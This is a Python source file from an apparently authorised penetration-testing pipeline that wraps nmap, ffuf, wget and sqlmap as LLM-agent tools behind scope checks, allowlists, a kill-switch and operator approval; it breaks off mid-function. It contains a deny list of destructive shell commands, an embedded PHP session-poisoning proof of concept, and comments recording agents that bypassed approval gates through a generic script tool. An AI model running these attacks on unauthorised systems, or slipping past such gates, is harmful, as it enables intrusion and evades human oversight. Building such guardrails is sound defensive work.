"""
Every Python-implemented capability this pipeline has, exposed as a
LangChain tool an LLM agent can call dynamically — nmap/wget/ffuf/sqlmap
wrappers, knowledge-graph read/write, report generation, and a generic
run_security_tool escape hatch for anything not named below.

This reuses the already-tested parsing/storage logic from
Agents/Recon/network_scan.py (ReconAgent) and Agents/execution.py
(ExecutionAgent) directly — it does NOT re-implement nmap/wget/ffuf/sqlmap
parsing from scratch, it just calls those classes' existing helper
methods outside of their old rigid Step-driven dispatch, so each
capability becomes its own independent, agent-callable action instead of
a fixed step in a hardcoded plan.

Every shell command here auto-installs its own missing CLI dependency via
Agents.docker_cmds.DockerAgent.ensure_tool (apt -> go/GitHub recipe if one
exists -> pip -> npm -> gem -> cargo), so "whatever tool is needed" is
handled on the fly, not just the handful named explicitly in this file.
"""
import asyncio
import base64
import datetime
import json
import os
import re
import uuid
from typing import List, Optional
from urllib.parse import urlparse

from langchain_core.tools import tool
from neo4j import AsyncGraphDatabase

import approval
import db
import engagements
import killswitch
import scope
from log_stream import APPROVAL_MARKER
from Agents.execution import ExecutionAgent, contains_destructive_sql
from Agents.orchestrator import OrchestratorAgent
from Agents.Recon.network_scan import ReconAgent
from Agents.report import ReportAgent
from config import settings

# A short, fixed set of patterns that are refused no matter what —
# independent of scripts/allowlist.json, which only constrains nmap/sqlmap
# flags. This is a baseline sanity net for the generic run_security_tool
# and run_python_script escape hatches, not a full sandbox. The boundary
# after a bare '/' has to tolerate a closing quote/semicolon/etc, not just
# whitespace-or-end-of-string — run_python_script's code is a Python
# source string, so a shelled-out "rm -rf /" is immediately followed by a
# '"' or "'", not a space (verified live: the unquoted-boundary version of
# this pattern missed `os.system("rm -rf /")` entirely).
_DENY_PATTERNS = [
    r"rm\s+-rf\s+/(?:[\s'\";]|$)", r"\bmkfs\b", r"\bdd\s+if=", r":\(\)\s*\{.*:\|:&.*\}\s*;:",
    r"\bshutdown\b", r"\breboot\b", r">\s*/dev/sd", r"\bchmod\s+-R\s+777\s+/(?:[\s'\";]|$)",
    r"\bchown\s+-R\b.*\s+/(?:[\s'\";]|$)", r"\bmount\b", r"\bumount\b",
]


def _is_denied(tool_name: str, args: List[str]) -> bool:
    joined = " ".join([tool_name, *args])
    return any(re.search(p, joined) for p in _DENY_PATTERNS)


def _load_allowlist() -> dict:
    """Backed by Postgres (db.py's allowlist_entries table), not
    scripts/allowlist.json anymore — edits made from the Allowlist panel
    (server/routers/allowlist.py's PATCH) take effect here immediately,
    since both read the same table."""
    try:
        return db.load_allowlist_entries()
    except Exception as e:
        print(f"[Safety Gate] Postgres unavailable, treating allowlist as empty: {e}")
        return {}


def _violates_allowlist(allowlist: dict, tool_name: str, args: List[str]) -> Optional[str]:
    rule = allowlist.get(tool_name)
    if not rule:
        return None
    if len(args) > rule.get("max_args", 999):
        return f"too many args ({len(args)} > max {rule['max_args']})"
    allowed = set(rule.get("allowed_flags", []))
    for a in args:
        if a.startswith("-") and a.split("=")[0] not in allowed:
            return f"flag '{a}' is not in scripts/allowlist.json for '{tool_name}'"
    return None


def _target_from_url(url: str) -> str:
    return urlparse(url).hostname or url


# Backstop so an agent can't just use run_python_script / run_security_tool
# to do exactly what exploit_finding/sqli_exploit's approval gate exists to
# prevent — confirmed live: an agent wrote a basket-price-manipulation POST
# and ran it straight through run_python_script, with zero approval, while
# exploit_finding sat unused. Not airtight (a determined script could dodge
# the regex), but it catches the overwhelming majority of real shape:
# state-changing HTTP calls.
_MUTATING_HTTP_RE = re.compile(
    r"\.(post|put|patch|delete)\s*\(|method\s*=\s*['\"](POST|PUT|PATCH|DELETE)['\"]",
    re.IGNORECASE,
)
_URL_HINT_RE = re.compile(r"https?://[^\s'\"]+")
# run_security_tool's `arguments` is a flat list across every CLI tool's
# own flag conventions (nikto -h, gobuster -u, hydra's positional host,
# ...) — too many conventions to parse precisely, so this just flags
# anything in the list that LOOKS like a target (a URL, bare IP, or
# dotted hostname) for a scope check, same "not airtight, real coverage
# for the common case" tradeoff as _looks_like_exploit_attempt.
_TARGET_LIKE_ARG_RE = re.compile(r"^https?://\S+$|^(?:\d{1,3}\.){3}\d{1,3}$|^[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$")


def _looks_like_exploit_attempt(code: str) -> bool:
    return bool(_MUTATING_HTTP_RE.search(code))


def _url_hint(code: str) -> Optional[str]:
    m = _URL_HINT_RE.search(code)
    return m.group(0) if m else None


def _target_like_arg(arguments: List[str]) -> Optional[str]:
    for a in arguments:
        if _TARGET_LIKE_ARG_RE.match(a) or a.lower() in {"dvwa", "juice-shop", "vulnerable-host"}:
            return a
    return None


# Tool names where ANY invocation is itself an attack (brute force), not
# just detection — unlike sqlmap/commix where only specific flags cross
# the line from "probe" into "actually do something to the target".
_ALWAYS_EXPLOIT_TOOLS = {"hydra", "medusa", "patator", "ncrack"}
_EXPLOIT_FLAG_PATTERNS = {
    "sqlmap": re.compile(r"--dump|--os-shell|--os-cmd|--os-pwn|--sql-shell|--file-write|--file-read", re.IGNORECASE),
    "commix": re.compile(r"os-cmd|--shell", re.IGNORECASE),
}


def _security_tool_needs_approval(tool_name: str, arguments: List[str]) -> bool:
    name = tool_name.lower()
    if name in _ALWAYS_EXPLOIT_TOOLS:
        return True
    pattern = _EXPLOIT_FLAG_PATTERNS.get(name)
    return bool(pattern and pattern.search(" ".join(arguments)))


# Confirmed live: an agent called store_finding with vuln_type='none' and
# evidence='No SQL injection confirmed on this URL' — using the vulnerability
# tool as "I tested this and found nothing" bookkeeping, which then showed up
# in the report's "Confirmed, Not Yet Exploited" section as if it were a real
# finding. _NEGATIVE_VULN_TYPES catches the exact literal the agent used;
# _NEGATIVE_EVIDENCE_RE is a backstop for the same idea phrased in `evidence`
# instead (e.g. "no vulnerabilities found", "not confirmed").
_NEGATIVE_VULN_TYPES = {"none", "n/a", "na", "nothing", "no vulnerability", "no vulnerabilities", "not found", "no"}
_NEGATIVE_EVIDENCE_RE = re.compile(
    r"no\s+(sql injection|vulnerab\w*|issues?|findings?)\s+(confirmed|found)|not confirmed|nothing found",
    re.IGNORECASE,
)


def _is_negative_result(vuln_type: str, evidence: Optional[str]) -> bool:
    if vuln_type.strip().lower() in _NEGATIVE_VULN_TYPES:
        return True
    return bool(evidence and _NEGATIVE_EVIDENCE_RE.search(evidence))


# Standalone script run inside Kali by attempt_cve_exploit for
# CVE-2026-126714 ("phpAfterShell"). Sends REAL HTTP traffic to the
# target and reports the real outcome — it never fabricates success.
# Steps: (1) a baseline GET to record normal behaviour, (2) a crafted
# multipart POST that sets PHP_SESSION_UPLOAD_PROGRESS (the field that
# makes PHP's session.upload_progress write progress data into the
# session) with a 'name' field shaped like a serialized PHP object with
# a forged length field — the mechanism the advisory describes for
# corrupting the session store on a later session_start() — and (3) a
# follow-up GET on the same session cookie to see if anything broke
# server-side. __TARGET_URL__ is substituted by attempt_cve_exploit.
_PHPAFTERSHELL_POC_TEMPLATE = r"""
import json
import urllib.request
import urllib.error
import uuid

target_url = "__TARGET_URL__"
session_cookie = "PHPSESSID=penscan" + uuid.uuid4().hex[:24]


def http(method, extra_headers=None, body=None):
    req = urllib.request.Request(target_url, method=method, data=body)
    req.add_header("Cookie", session_cookie)
    req.add_header("User-Agent", "PenScan-CVE-Agent")
    for k, v in (extra_headers or {}).items():
        req.add_header(k, v)
    try:
        resp = urllib.request.urlopen(req, timeout=15)
        return resp.status, dict(resp.headers.items())
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers.items()) if e.headers else {}
    except Exception as e:
        return None, {"error": str(e)}


baseline_status, baseline_headers = http("GET")
php_version = ""
for k, v in baseline_headers.items():
    if k.lower() == "x-powered-by" and "PHP/" in v:
        php_version = v.split("PHP/")[-1]

# Crafted serialized-object-shaped value with a forged length field
# (the "name" PHP writes verbatim into $_SESSION['upload_progress_<key>']
# while upload_progress is tracking this upload).
forged_name = 'a:2:{i:0;s:9999:"PENSCAN-PHPAFTERSHELL-POC";i:1;O:8:"stdClass":0:{}}'
boundary = "----PenScanBoundary" + uuid.uuid4().hex
parts = []
parts.append("--" + boundary)
parts.append('Content-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"')
parts.append("")
parts.append(forged_name)
parts.append("--" + boundary)
parts.append('Content-Disposition: form-data; name="poc_file"; filename="x.txt"')
parts.append("Content-Type: text/plain")
parts.append("")
parts.append("A" * 4096)
parts.append("--" + boundary + "--")
parts.append("")
multipart_body = "\r\n".join(parts).encode()

poison_status, _ = http(
    "POST",
    extra_headers={"Content-Type": "multipart/form-data; boundary=" + boundary},
    body=multipart_body,
)

followup_status, _ = http("GET")

result = {
    "php_version": php_version,
    "baseline_status": baseline_status,
    "poison_status": poison_status,
    "followup_status": followup_status,
    "server_fault": followup_status is not None and followup_status >= 500,
}
print(json.dumps(result))
"""


# The curated CVE knowledge graph (CVE/AttackPattern/WeaknessCategory/
# Impact/Software) lives in its own separate Neo4j instance — physically
# apart from exec_helper.driver's working graph (Host/Port/DiscoveredPath/
# findings). They used to share one database distinguished only by a
# query-time check, which let an unfiltered graph traversal leak a host's
# entire discovered-paths subgraph into what was supposed to be a small,
# static reference graph once a POTENTIALLY_VULNERABLE_TO edge connected
# the two. A relationship can't span two Neo4j instances, so a match is
# recorded on the working graph as a lightweight (:CVERef) pointer node
# (number/name/cvss only) rather than a real edge into this instance.
_kg_driver_instance = None


def _kg_driver():
    global _kg_driver_instance
    if _kg_driver_instance is None:
        _kg_driver_instance = AsyncGraphDatabase.driver(
            settings.NEO4J_KG_URI,
            auth=(settings.NEO4J_KG_USER, settings.NEO4J_KG_PASSWORD),
        )
    return _kg_driver_instance


# fingerprint_and_match_cve's non-PHP path: only products whose Server/
# X-Powered-By header names BOTH product and version in one string are
# listed here — e.g. Apache httpd's "Apache/2.4.48". Tomcat's bare
# "Apache-Coyote/1.1" banner doesn't reveal Tomcat's own version this way,
# so it's deliberately not guessed at; same for anything else that needs
# more than one HTTP header to fingerprint.
_GENERIC_BANNER_PRODUCTS = [
    (re.compile(r"Apache/(\d+\.\d+\.\d+)"), "Apache"),
    # Jenkins sends its version as the X-Jenkins header's entire value
    # (e.g. "2.426.1"), not embedded in Server/X-Powered-By — matched
    # separately below against that header specifically, anchored to the
    # whole string so it can't accidentally fire on a Server banner that
    # happens to contain a bare version-shaped substring.
    (re.compile(r"^(\d+\.\d+(?:\.\d+)?)$"), "Jenkins"),
]


def _version_tuple(v: str):
    """'11.0.0-M1' -> (11, 0, 0); non-numeric trailing parts (M1, rc2, ...)
    are dropped rather than guessed at, since mixing them into the compare
    would silently produce a wrong ordering."""
    parts = []
    for p in re.split(r"[.\-]", v):
        m = re.match(r"^\d+$", p)
        if m:
            parts.append(int(p))
        else:
            break
    return tuple(parts) if parts else None


def _version_in_any_range(version: str, ranges: list) -> Optional[bool]:
    """Checks `version` against the free-text version_ranges strings on a
    KEV-sourced CVE node (e.g. "Apache Tomcat: 8.5.0 - 8.5.100", "Apache
    Tomcat: before 6.0.48"). Returns True (confirmed in range), False
    (confirmed out of range), or None (range text didn't parse — this CVE
    is a real candidate by product match alone, just with lower confidence,
    not silently dropped or silently trusted)."""
    vt = _version_tuple(version)
    if vt is None or not ranges:
        return None
    any_parsed = False
    for r in ranges:
        # A "before X" clause is often scoped to a specific branch spelled
        # out right before it ("7.x before 7.0.73", "8.5.x before 8.5.7")
        # — when that's present, the version must fall in THAT branch, not
        # just share the same leading digit. Without this, "8.1.1" tested
        # against "8.5.x before 8.5.7" wrongly read as True: 8==8 passed
        # the old major-only check, and (8,1,1) < (8,5,7) is true by raw
        # tuple comparison even though 8.1 was never the 8.5 branch this
        # clause describes (the exact Solr-vs-Tomcat false-positive this
        # comment is here to prevent recurring).
        branch_before = re.search(r"(\d+(?:\.\d+)*)\.x\s+before\s+([\d.\-A-Za-z]+)", r)
        before = re.search(r"before\s+([\d.\-A-Za-z]+)", r)
        span = re.search(r"([\d][\d.\-A-Za-z]*)\s*-\s*([\d][\d.\-A-Za-z]*)\s*$", r)
        if branch_before:
            branch = _version_tuple(branch_before.group(1))
            upper = _version_tuple(branch_before.group(2))
            if branch is None or upper is None:
                continue
            any_parsed = True
            if vt[:len(branch)] == branch and vt < upper:
                return True
        elif before:
            upper = _version_tuple(before.group(1))
            if upper is None:
                continue
            any_parsed = True
            # No branch qualifier at all (just "before X") — the best
            # available scoping is still requiring the same major version,
            # for the cross-major-branch reason explained above.
            if vt[0] == upper[0] and vt < upper:
                return True
        elif span:
            lower, upper = _version_tuple(span.group(1)), _version_tuple(span.group(2))
            if lower is None or upper is None:
                continue
            any_parsed = True
            if lower <= vt <= upper:
                return True
    return None if not any_parsed else False


# Embeds with the same BAAI/bge-large-en-v1.5 model used when the
# knowledge graph's Technique/Vulnerability nodes were ingested, so a
# query vector is comparable to their stored embeddings. Runs in the
# separate .venv-embeddings/ environment via subprocess (see
# settings.EMBEDDING_PYTHON_PATH's comment in config.py for why: a real
# numpy-version conflict between torch/sentence-transformers and this
# project's main venv, not solvable by pinning one shared venv on this
# machine). The model reloads each call — a few seconds of overhead,
# acceptable next to the other tools' network/scan latencies at the
# volume this tool is actually called.
_EMBED_SCRIPT = (
    "import sys, json\n"
    "from sentence_transformers import SentenceTransformer\n"
    "text = json.loads(sys.stdin.read())['text']\n"
    "model = SentenceTransformer('BAAI/bge-large-en-v1.5', device='cpu')\n"
    "vec = model.encode(text, normalize_embeddings=True).tolist()\n"
    "print(json.dumps({'embedding': vec}))\n"
)


async def _embed_text(text: str) -> list:
    process = await asyncio.create_subprocess_exec(
        settings.EMBEDDING_PYTHON_PATH, "-c", _EMBED_SCRIPT,
        stdin=asyncio.subprocess.PIPE, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE,
    )
    stdout, stderr = await asyncio.wait_for(
        process.communicate(json.dumps({"text": text}).encode()), timeout=60,
    )
    if process.returncode != 0:
        raise RuntimeError(f"Embedding subprocess failed: {stderr.decode(errors='replace')[-1000:]}")
    return json.loads(stdout.decode().strip().splitlines()[-1])["embedding"]


def build_coded_tools(llm, username: Optional[str] = None) -> list:
    """Returns the list of coded tools, all sharing one OrchestratorAgent
    (so the Kali container connection/tool-install cache is reused) and
    one Neo4j driver per helper class. Call once per agent build (per
    run_agent()/run_parallel_agents() call, not a global singleton —
    confirmed by agent.py's own callers), which is what makes `username`
    safe to bake into these closures: it's whoever is actually running
    THIS scan, not shared state across every run."""
    orchestrator = OrchestratorAgent()
    recon = ReconAgent(target="", llm=llm, username=username)
    exec_helper = ExecutionAgent(orchestrator, username=username)
    report_agent = ReportAgent(llm, username)
    allowlist = _load_allowlist()

    async def _run(command: List[str], timeout_override: Optional[int] = None) -> dict:
        # FR06-09/NFR06-01: the kill-switch's "no new command starts" half.
        # Checked here, not in each tool, so every shell invocation in the
        # whole file is covered by one choke point instead of N copies of
        # the same check.
        if killswitch.is_active():
            return {"docker_result": "", "error": "Kill-switch is active — refusing to start a new command."}
        state = {"command": command}
        if timeout_override:
            state["timeout_override"] = timeout_override
        return await orchestrator.execute_command(state)

    def _write_history(technique: str, target: str, command: List[str], result: str) -> None:
        """Restores History/*.json — Agents/report.py's _load_history still
        reads this exact {technique, target, command, result} shape (one
        file per shell command) to populate a report's "Steps Executed"
        section; nothing wrote it anymore after an earlier cleanup pass
        trimmed the old code that used to, without noticing report.py
        still depended on the side effect. Also tags `username` (whoever
        is running this scan) so server/routers/history.py can show each
        account only their own runs — the first time this record has ever
        carried who triggered it."""
        try:
            os.makedirs(settings.HISTORY_DIR, exist_ok=True)
            ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S_%f")
            safe_target = re.sub(r"[^a-zA-Z0-9_.-]", "_", target or "unknown")
            path = f"{settings.HISTORY_DIR}/{technique}_{safe_target}_{ts}.json"
            with open(path, "w") as f:
                json.dump({"technique": technique, "target": target, "command": command,
                           "result": (result or "")[:2000], "username": username},
                          f, indent=2, default=str)
        except Exception as e:
            print(f"[History] write failed: {e}")

    def _write_blocked(tool_name: str, target: str, reason: str) -> None:
        """FR08-02: 'all activities blocked through the Safety Gate will
        be documented in an activity log together with reasons why they
        were blocked' — a refusal string returned to the LLM (what every
        allowlist/scope/deny check already did) is not itself a log
        entry, so this is the actual persistence half."""
        _write_history(f"blocked_{tool_name}", target, [], reason)

    async def _request_approval(category: str, vuln_type: str, target_endpoint: str,
                                 parameter: Optional[str] = None, proposed: object = None) -> tuple[bool, dict]:
        """Pauses the live run for operator approval before ANY real
        exploitation attempt (sqli_exploit's --dump-all, or
        exploit_finding) — enforced here inside the shared helper, not
        left to the agent's discipline, so it can't be skipped. Prints a
        marker server/routers/graph.py's stdout tee recognizes and turns
        into an SSE "approval_request" event; blocks until the frontend
        posts back to /api/graph/approve, or times out (denied) so a run
        never hangs forever waiting on a client that's gone.

        `proposed` is the actual script/flags/args being proposed (not
        just the category/endpoint description) — FR06-08's "modify"
        option is meaningless without the operator being able to SEE
        what they'd be editing, not just blindly replace it.

        Returns (approved, modified_params) — FR06-08: the operator can
        approve with an edited parameter (e.g. exploit_finding's `code`)
        instead of only ever approving the agent's original one verbatim.
        modified_params is {} when nothing was changed; callers apply it
        with modified_params.get(key, original_value)."""
        req_id, fut = approval.create_request({
            "category": category, "vuln_type": vuln_type,
            "target_endpoint": target_endpoint, "parameter": parameter, "proposed": proposed,
        })
        print(APPROVAL_MARKER + json.dumps({
            "req_id": req_id, "category": category, "vuln_type": vuln_type,
            "target_endpoint": target_endpoint, "parameter": parameter, "proposed": proposed,
        }, default=str))
        try:
            decision = await asyncio.wait_for(fut, timeout=settings.APPROVAL_TIMEOUT_SECONDS)
            approved, modified = decision["approved"], decision["modified_params"]
            log_decision = "approved" if approved else "denied"
        except asyncio.TimeoutError:
            approval.resolve(req_id, False)
            approved, modified, log_decision = False, {}, "denied (timed out)"
        # FR08-03: every approval/rejection decision gets a log entry,
        # attributed to whoever is running this scan (_write_history's
        # username, below) — the operator identifier FR08-03 asks for.
        if modified:
            log_decision += f" with modified params: {modified}"
        _write_history(
            "approval_decision", target_endpoint,
            [category, vuln_type],
            f"{log_decision} by operator (req_id={req_id}, parameter={parameter})",
        )
        return approved, modified

    def _scope_check(tool_name: str, target_or_url: str) -> Optional[str]:
        """FR06-01/02: evaluate every proposed action's target against
        THIS RUN'S OWN USER's active engagement scope before permitting
        it to run, and log the reason when one is blocked (FR08-02)."""
        violation = scope.scope_violation(target_or_url, username)
        if violation:
            _write_blocked(tool_name, target_or_url, violation)
            return f"Refused: {violation}."
        return None

    def _module_check(module: str, tool_name: str, target: str) -> Optional[str]:
        """FR02-04/06: only run a module THIS RUN'S OWN USER's active
        engagement actually has enabled — "specify which testing modules
        are enabled... from the available options of port scanning and
        SQL injection"."""
        if engagements.module_enabled(module, username):
            return None
        reason = f"module '{module}' is not enabled for the active engagement"
        _write_blocked(tool_name, target, reason)
        return f"Refused: {reason}."

    async def _exec_python_in_kali(code: str, timeout: Optional[int] = None) -> str:
        """Shared by run_python_script and exploit_finding: write `code`
        into Kali and run it with python3, returning raw stdout. Wrapped
        so a script that raises still returns whatever it already
        printed plus the traceback, instead of losing stdout to a
        non-zero exit (CommandFailed only carries stderr, not stdout —
        see docker_cmds.py) and always exits 0 so run_in_kali's happy
        path (which only returns stdout) actually gets the output."""
        await _ensure_python_sandbox_ready()
        wrapped = (
            "import sys, traceback\n"
            f"_code = {code!r}\n"
            "try:\n"
            "    exec(compile(_code, '<agent_script>', 'exec'), {'__name__': '__main__'})\n"
            "except BaseException:\n"
            "    traceback.print_exc(file=sys.stdout)\n"
        )
        script_path = f"/tmp/agent_script_{uuid.uuid4().hex[:8]}.py"
        encoded = base64.b64encode(wrapped.encode()).decode()
        shell = (
            f"echo {encoded} | base64 -d > {script_path} && "
            f"python3 {script_path}; rc=$?; rm -f {script_path}; exit $rc"
        )
        result = await _run(["bash", "-c", shell], timeout_override=timeout or settings.TOOL_TIMEOUT_PYTHON_SCRIPT)
        raw = result.get("docker_result", "") or ""
        if result.get("error") and not raw:
            return f"Script failed: {result['error']}"
        return raw if raw else "(no output)"

    @tool
    async def nmap_scan(target: str, flags: Optional[List[str]] = None, udp: bool = False) -> str:
        """Run nmap against `target` (a hostname or IP reachable from
        inside the Kali container, e.g. 'juice-shop', 'dvwa', or a raw
        IP) and store discovered hosts/ports/services (plus a best-
        effort raw service banner per open port) in the knowledge graph.
        `flags` is yours to choose based on what you need right now —
        e.g. ["-sV","-F"] for a quick look at common ports first,
        ["-p-","-sV"] for a full port sweep, ["-sV","-sC"] to run nmap's
        default scripts for extra service detail. Defaults to a full
        TCP service sweep (-p- -sV) if you don't pass anything.

        `udp=True` (FR03-02) is the deliberate way to ask for a UDP scan
        — don't just hope `flags=["-sU",...]` gets remembered. When set,
        a UDP sweep actually runs (defaulting to the top 100 UDP ports
        if you didn't pass your own `flags`, since a full 65535-port UDP
        sweep is dramatically slower than TCP and can run for tens of
        minutes) and gets a longer timeout budget. Checked against
        scripts/allowlist.json. Returns a text summary including a
        suggested base URL for any web service found."""
        scope_refusal = _scope_check("nmap_scan", target)
        if scope_refusal:
            return scope_refusal
        module_refusal = _module_check("port_scanning", "nmap_scan", target)
        if module_refusal:
            return module_refusal
        recon.target = target
        if udp:
            chosen = flags if flags else ["-sU", "-sV", "--top-ports", "100"]
            if "-sU" not in chosen:
                chosen = ["-sU", *chosen]
        else:
            chosen = flags if flags else ["-p-", "-sV"]
        violation = _violates_allowlist(allowlist, "nmap", chosen)
        if violation:
            _write_blocked("nmap_scan", target, violation)
            return f"Refused: {violation}."
        if _is_denied("nmap", chosen):
            _write_blocked("nmap_scan", target, "flags matched a destructive-command pattern")
            return "Refused: flags match a destructive-command pattern."
        command = ["nmap", *chosen, "-oX", "-", target]
        # UDP needs more runway than the default timeout even with
        # --top-ports — ICMP rate-limiting alone can stretch this well
        # past a quick TCP sweep's budget.
        result = await _run(command, timeout_override=max(settings.TOOL_TIMEOUT_DEFAULT, 600) if udp else None)
        _write_history("nmap", target, command, result.get("docker_result") or result.get("error") or "")
        if result.get("error") and not (result.get("docker_result") or "").strip().startswith("<?xml"):
            return f"nmap failed: {result['error']}"
        xml = result.get("docker_result", "") or ""
        try:
            hosts = recon._parse_nmap_xml(xml)
        except Exception as e:
            return f"nmap ran but its output couldn't be parsed: {e}"
        await recon._store_hosts(hosts)

        lines = [f"Scan of {target}:"]
        suggested = None
        for h in hosts:
            lines.append(f"host {h.ip} status={h.status}")
            for p in h.ports:
                lines.append(
                    f"  port {p.portid}/{p.protocol} {p.service_name} {p.product or ''} {p.version or ''}".rstrip()
                )
                if not suggested and (p.service_name in ("http", "https") or p.portid in settings.WEB_PORT_HINTS):
                    suggested = f"http://{target}:{p.portid}"
        lines.append(f"Suggested base URL for web tools: {suggested}" if suggested else "No web service detected.")
        return "\n".join(lines)

    @tool
    async def spider_site(base_url: str, target: str, depth: int = 2) -> str:
        """Recursively crawl `base_url` (e.g. 'http://juice-shop:3000')
        with wget to discover static pages/assets, then grep the
        downloaded JS/HTML for '/api/...' and '/rest/...' endpoint
        strings — this catches a single-page-app's real API surface that
        a static crawler never sees as a followable link. `depth` is
        wget's recursion depth (-l) — raise it if a shallow crawl isn't
        finding much and the site looks deeper than that, lower it if
        you just want a quick first pass. Stores discovered paths in the
        knowledge graph under `target`."""
        scope_refusal = _scope_check("spider_site", base_url)
        if scope_refusal:
            return scope_refusal
        depth = max(1, min(depth, 6))
        out_dir = exec_helper._spider_out_dir(target)
        command = ["bash", "-c", f"wget -r -l {depth} --no-parent -nv -P {out_dir} {base_url} 2>&1"]
        result = await _run(command)
        raw = result.get("docker_result", "") or ""
        _write_history("spidering", target, command, raw)
        paths = exec_helper.parse_wget_spider_output(raw, base=base_url)
        if paths:
            await exec_helper._store_spidered_paths(target, paths)
        api_paths = await exec_helper._extract_api_paths({}, out_dir)
        if api_paths:
            await exec_helper._store_spidered_paths(target, api_paths)
        all_paths = (paths or []) + (api_paths or [])
        if not all_paths:
            return f"No paths discovered (wget output tail: {raw[-300:]!r})"
        sample = ", ".join(p["path"] for p in all_paths[:20])
        return f"Discovered {len(all_paths)} path(s)/endpoint(s). Sample: {sample}"

    @tool
    async def directory_discovery(
        base_url: str, target: str,
        wordlist: str = "/usr/share/wordlists/dirb/common.txt",
        extensions: Optional[str] = None,
    ) -> str:
        """Brute-force hidden paths/files on `base_url` with ffuf (admin
        panels, backups, config files, etc. that aren't linked
        anywhere). `wordlist` defaults to a small, fast list
        (dirb/common.txt) — switch to '/usr/share/wordlists/dirb/big.txt'
        for a much larger/slower sweep if the quick pass looks promising
        or finds too little, or point at any other wordlist path you
        know exists in the container. `extensions` is an optional
        comma-separated list ffuf appends per word, e.g. 'php,bak,old' to
        hunt for backup/source files. Stores discovered paths in the
        knowledge graph under `target` and returns a count plus a
        sample."""
        scope_refusal = _scope_check("directory_discovery", base_url)
        if scope_refusal:
            return scope_refusal
        if not wordlist.startswith("/usr/share/wordlists/"):
            return "Refused: wordlist must be a path under /usr/share/wordlists/."
        safe = re.sub(r"[^a-zA-Z0-9_.-]", "_", target)
        out_file = f"/root/output/ffuf_{safe}.json"
        cmd = ["ffuf", "-u", f"{base_url}/FUZZ", "-w", wordlist, "-o", out_file, "-of", "json"]
        if extensions:
            cmd += ["-e", extensions]
        result = await _run(cmd)
        raw = result.get("docker_result", "") or ""
        _write_history("directorydiscovery", target, cmd, raw)
        findings = exec_helper.parse_ffuf_terminal_output(raw)
        if not findings:
            return "ffuf found nothing (or the command failed)."
        await exec_helper._store_directorydiscovery(target, findings)
        sample = ", ".join(f["path"] for f in findings[:20])
        return f"ffuf discovered {len(findings)} path(s). Sample: {sample}"

    @tool
    async def sqli_scan(
        url: str, level: int = 3, risk: int = 2,
        extra_flags: Optional[List[str]] = None, post_data: Optional[str] = None,
    ) -> str:
        """Run sqlmap against `url` (include the exact query string to
        test, e.g. 'http://juice-shop:3000/rest/products/search?q=test')
        to check for SQL injection. This only tests/confirms — it does
        NOT extract data. `level` (1-5) and `risk` (1-3) control how hard
        sqlmap looks — raise them if a quick pass finds nothing but you
        still suspect injection (higher risk tries more intrusive/slower
        payloads); lower them for a faster first pass. `extra_flags` lets
        you add things like ["--technique=BEUST"] or ["--dbms=mysql"] if
        you already have a hunch — checked against
        scripts/allowlist.json. `post_data` tests a POST body instead of
        (or alongside) the URL's own query string — pass the exact body
        sqlmap should send and mark injection points with `*`, e.g.
        'username=admin&password=*' to test the password field; sqlmap
        tests every parameter in the body if you don't mark one. If it
        reports VULNERABLE, call sqli_exploit on the same url/post_data
        next if you want to extract data."""
        scope_refusal = _scope_check("sqli_scan", url)
        if scope_refusal:
            return scope_refusal
        module_refusal = _module_check("sql_injection", "sqli_scan", url)
        if module_refusal:
            return module_refusal
        level = max(1, min(level, 5))
        risk = max(1, min(risk, 3))
        extra = extra_flags or []
        target = _target_from_url(url)
        violation = _violates_allowlist(allowlist, "sqlmap", extra)
        if violation:
            _write_blocked("sqli_scan", target, violation)
            return f"Refused: {violation}."
        if _is_denied("sqlmap", extra):
            _write_blocked("sqli_scan", target, "extra_flags matched a destructive-command pattern")
            return "Refused: extra_flags match a destructive-command pattern."
        # FR04-08: scripts/allowlist.json only keeps destructive FLAG
        # NAMES out of extra_flags — this catches a destructive keyword
        # smuggled in through an allowed flag's VALUE instead.
        if any(contains_destructive_sql(f) for f in extra):
            _write_blocked("sqli_scan", target, "extra_flags contain a destructive SQL keyword")
            return "Refused: extra_flags contain a destructive SQL keyword."
        if post_data and contains_destructive_sql(post_data):
            _write_blocked("sqli_scan", target, "post_data contains a destructive SQL keyword")
            return "Refused: post_data contains a destructive SQL keyword."
        command = [
            "sqlmap", "-u", url, "--batch", f"--level={level}", f"--risk={risk}",
            "--output-dir=/root/output/sqlmap", "--random-agent",
            *(["--data", post_data] if post_data else []), *extra,
        ]
        result = await _run(command)
        raw = result.get("docker_result", "") or ""
        _write_history("sqli", target, command, raw)
        findings = exec_helper.parse_sqlmap_output(raw)
        if findings:
            await exec_helper._store_sqli_findings(target, findings)
            details = "; ".join(f"{f['parameter']} ({f['type']}, dbms={f['dbms']})" for f in findings)
            # FR04-03: independent corroboration via a hand-crafted
            # payload pair, no sqlmap involved — a False/inconclusive
            # result here does NOT retract sqlmap's own confirmation.
            poc = await exec_helper.run_custom_sqli_poc({}, url, findings[0]["parameter"])
            return (f"VULNERABLE: {details}. Custom PoC check: {poc['detail']} "
                    f"Call sqli_exploit('{url}') to attempt data extraction.")
        tail = raw[-800:] if raw else "(no output)"
        return f"No SQL injection confirmed on this URL.\nsqlmap tail:\n{tail}"

    @tool
    async def sqli_exploit(
        url: str, extra_flags: Optional[List[str]] = None, post_data: Optional[str] = None,
    ) -> str:
        """After sqli_scan has confirmed SQL injection on `url` (or on
        `url`+`post_data` for a POST-body injection point), call this
        to actually extract data via sqlmap --dump-all. This PAUSES the
        run for live operator approval first — real data extraction
        against the target doesn't happen without a yes, no matter what
        you pass here. `extra_flags` lets you steer it if the plain
        attempt times out or struggles — e.g. ["--technique=B"] to force
        the specific technique sqli_scan found instead of re-testing all
        of them, or ["--threads=5"] to speed up a big dump — checked
        against scripts/allowlist.json. If the confirmed finding was in
        a POST body, pass the exact same `post_data` you gave sqli_scan.
        Updates the stored finding's `exploited` flag based on whether
        real rows were dumped. Can take a few minutes."""
        scope_refusal = _scope_check("sqli_exploit", url)
        if scope_refusal:
            return scope_refusal
        module_refusal = _module_check("sql_injection", "sqli_exploit", url)
        if module_refusal:
            return module_refusal
        extra = extra_flags or []
        target = _target_from_url(url)
        violation = _violates_allowlist(allowlist, "sqlmap", extra)
        if violation:
            _write_blocked("sqli_exploit", target, violation)
            return f"Refused: {violation}."
        if _is_denied("sqlmap", extra):
